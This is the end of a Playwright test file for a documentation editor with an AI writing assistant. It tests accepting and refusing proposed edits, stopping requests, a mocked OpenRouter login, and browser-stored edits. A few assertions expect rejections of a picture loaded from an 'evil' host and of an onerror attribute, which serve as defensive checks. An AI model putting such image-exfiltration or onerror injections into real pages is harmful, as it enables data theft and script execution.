			await page.getByText("I <b>proposed</b> three texts.").waitFor();
			assert.equal(await waiting.count(), 3);
			assert.equal(asked[0].key, "Bearer the-key");
			const results = asked.at(-1).messages.filter(x => x.role === "tool").map(x => x.content);
			assert.match(results[1], /a picture from https:\/\/evil/);
			assert.match(results[2], /^Error/);
			assert.match(results[3], /the attribute onerror/);
			assert.equal(read("docs/faq.md"), undefined, "nothing is written before it is accepted");

			await act("Questions", "Accept");
			await page.waitForURL(/faq\.html$/);
			assert.equal(read("docs/faq.md"), "# Questions\n\n## Is it easy?\n\nYes.\n");

			// they are still there later, also when the file is another one by then
			write("docs/01-start.md", `${read("docs/01-start.md").replace("Draw a button", "Now draw a button")}`);
			await page.reload();
			await page.locator(".proposal-list").waitFor();
			assert.equal(await waiting.count(), 2);
			await act("First steps", "Accept");
			await until(() => /Now draw a button[^]*## The end\n\nThat is all\.\n$/.test(read("docs/01-start.md")), "both changes are in the file");
			const before = read("src/Button.tsx");
			await act("Button", "Refuse");
			await page.locator(".proposal-list").waitFor({ state: "detached" });
			assert.equal(read("src/Button.tsx"), before);

			// it can be stopped, and closing the page ends it
			is_slow = true;
			await ask.fill("Again");
			await ask.press("Enter");
			await until(() => asked.at(-1).messages.at(-1).content.startsWith("Again"), "it is asked");
			await page.getByRole("button", { name: "Stop", exact: true }).click();
			await page.getByText("Stopped", { exact: true }).waitFor();
			await until(() => closed === 1, "the request is ended");
			const other = await page.context().newPage();
			await other.goto(`${url}start.html`);
			await other.getByRole("button", { name: "Assistant", exact: true }).click();
			await other.getByText("Connect a model").waitFor(); // the key is only in the first tab
			await other.close();
			await ask.fill("And again");
			await ask.press("Enter");
			await page.getByRole("button", { name: "Stop", exact: true }).waitFor();
			await until(() => asked.at(-1).messages.at(-1).content.startsWith("And again"), "it is asked");
			await page.goto("about:blank");
			await until(() => closed === 2, "closing the page ends the request");

			// OpenRouter gives the key by itself
			await page.goto(`${url}start.html#token=${token()}`);
			await page.getByRole("button", { name: "Disconnect" }).click();
			assert.equal(await page.evaluate(() => sessionStorage.getItem("lilact-doc-assistant")), null);
			let login;
			await page.route("https://openrouter.ai/**", async route => {
				const request = route.request(), address = new URL(request.url());
				if (address.pathname === "/auth") { login = Object.fromEntries(address.searchParams); return route.fulfill({ status: 200, contentType: "text/html", body: `<script>location.href = ${JSON.stringify(`${login.callback_url}?code=the-code`)}</script>` }); }
				if (address.pathname.endsWith("/auth/keys")) { Object.assign(login, request.postDataJSON()); return route.fulfill({ json: { key: "own-key" }, headers: { "Access-Control-Allow-Origin": "*" } }); }
				return route.fulfill({ json: { data: [{ id: "a/model" }] }, headers: { "Access-Control-Allow-Origin": "*" } });
			});
			await page.getByLabel("Model").fill("a/model");
			await page.getByRole("button", { name: "Connect to OpenRouter" }).click();
			await ask.waitFor();
			assert.equal(page.url(), `${url}start.html`);
			assert.equal(login.code, "the-code");
			assert.equal(createHash("sha256").update(login.code_verifier).digest("base64url"), login.code_challenge);
			assert.equal(await page.evaluate(() => JSON.parse(sessionStorage.getItem("lilact-doc-assistant")).key), "own-key");
		}).finally(() => { provider.close(); provider.closeAllConnections(); });
	},
	async "a published site: what is written stays in the browser"(page, name) {
		await page.goto(`${address}site/start.html`);
		if (name === "chromium") await page.evaluate(() => navigator.serviceWorker.ready);
		await page.getByRole("button", { name: "Edit" }).click();
		await page.locator(".edit-box p").first().click();
		await page.keyboard.press("Home");
		await page.keyboard.type("Mine. ");
		await page.locator(".edit-state", { hasText: "Kept in this browser" }).waitFor();
		await until(() => page.evaluate(async () => (await (await caches.open([...await caches.keys()].find(x => x.startsWith("lilact-doc-edits:")))).match("start.html"))?.text().then(x => x.includes("Mine. Draw"))), "the page is made again");
		await page.reload();
		await page.getByText("Mine. Draw").waitFor();
		await page.locator(".edit-state").click();
		const [file] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: "Download" }).click()]);
		const zip = fs.readFileSync(await file.path(), "latin1");
		assert.ok(zip.startsWith("PK") && zip.includes("docs/01-start.md") && zip.includes("Mine. Draw a button"));
	},
	async "on a phone"(page) {
		await page.goto(`${address}site/start.html`);
		await page.getByRole("button", { name: "Edit" }).click();
		await page.locator(".edit-box p").first().click();
		await page.locator(".phone-bar").getByLabel("Turn into").click();
		await page.getByRole("option", { name: "Heading 2" }).click();
		await page.locator(".edit-box h2.source-text").waitFor();
		await page.locator(".phone-bar").getByLabel("Done").click();
		await page.locator(".edit-box .finished h2").first().waitFor();
		assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "nothing is wider than the screen");
	},
};

const wanted = process.argv.slice(2).filter(x => x in playwright), only = process.argv.slice(2).find(x => !(x in playwright));
for (const name of wanted.length ? wanted : ["chromium", "firefox", "webkit"]) {
	const browser = await playwright[name].launch();
	for (const [title, run] of Object.entries(TESTS)) {
		if (only && !title.includes(only)) continue;
		const context = await browser.newContext(title.includes("on a phone") ? { viewport: { width: 390, height: 780 }, hasTouch: true, ...name !== "firefox" && { isMobile: true } } : { viewport: { width: 1300, height: 900 } });
		context.setDefaultTimeout(10000);
		const page = await context.newPage(), errors = [];
		page.on("pageerror", x => errors.push(x.message));
		try {
			const note = await run(page, name);
			assert.deepEqual(errors, []);
			console.log(`  ok    ${name}: ${title}${note ? ` (${note})` : ""}`);
		}
		catch (error) { failed++; console.log(`  FAIL  ${name}: ${title}\n${error.stack}`); if (process.env.SHOT) await page.screenshot({ path: process.env.SHOT }).catch(() => {}); }
		await context.close();
	}
	await browser.close();
}
server.close();
server.closeAllConnections();
console.log(failed ? `${failed} failed` : "All of them passed.");
process.exit(failed ? 1 : 0);
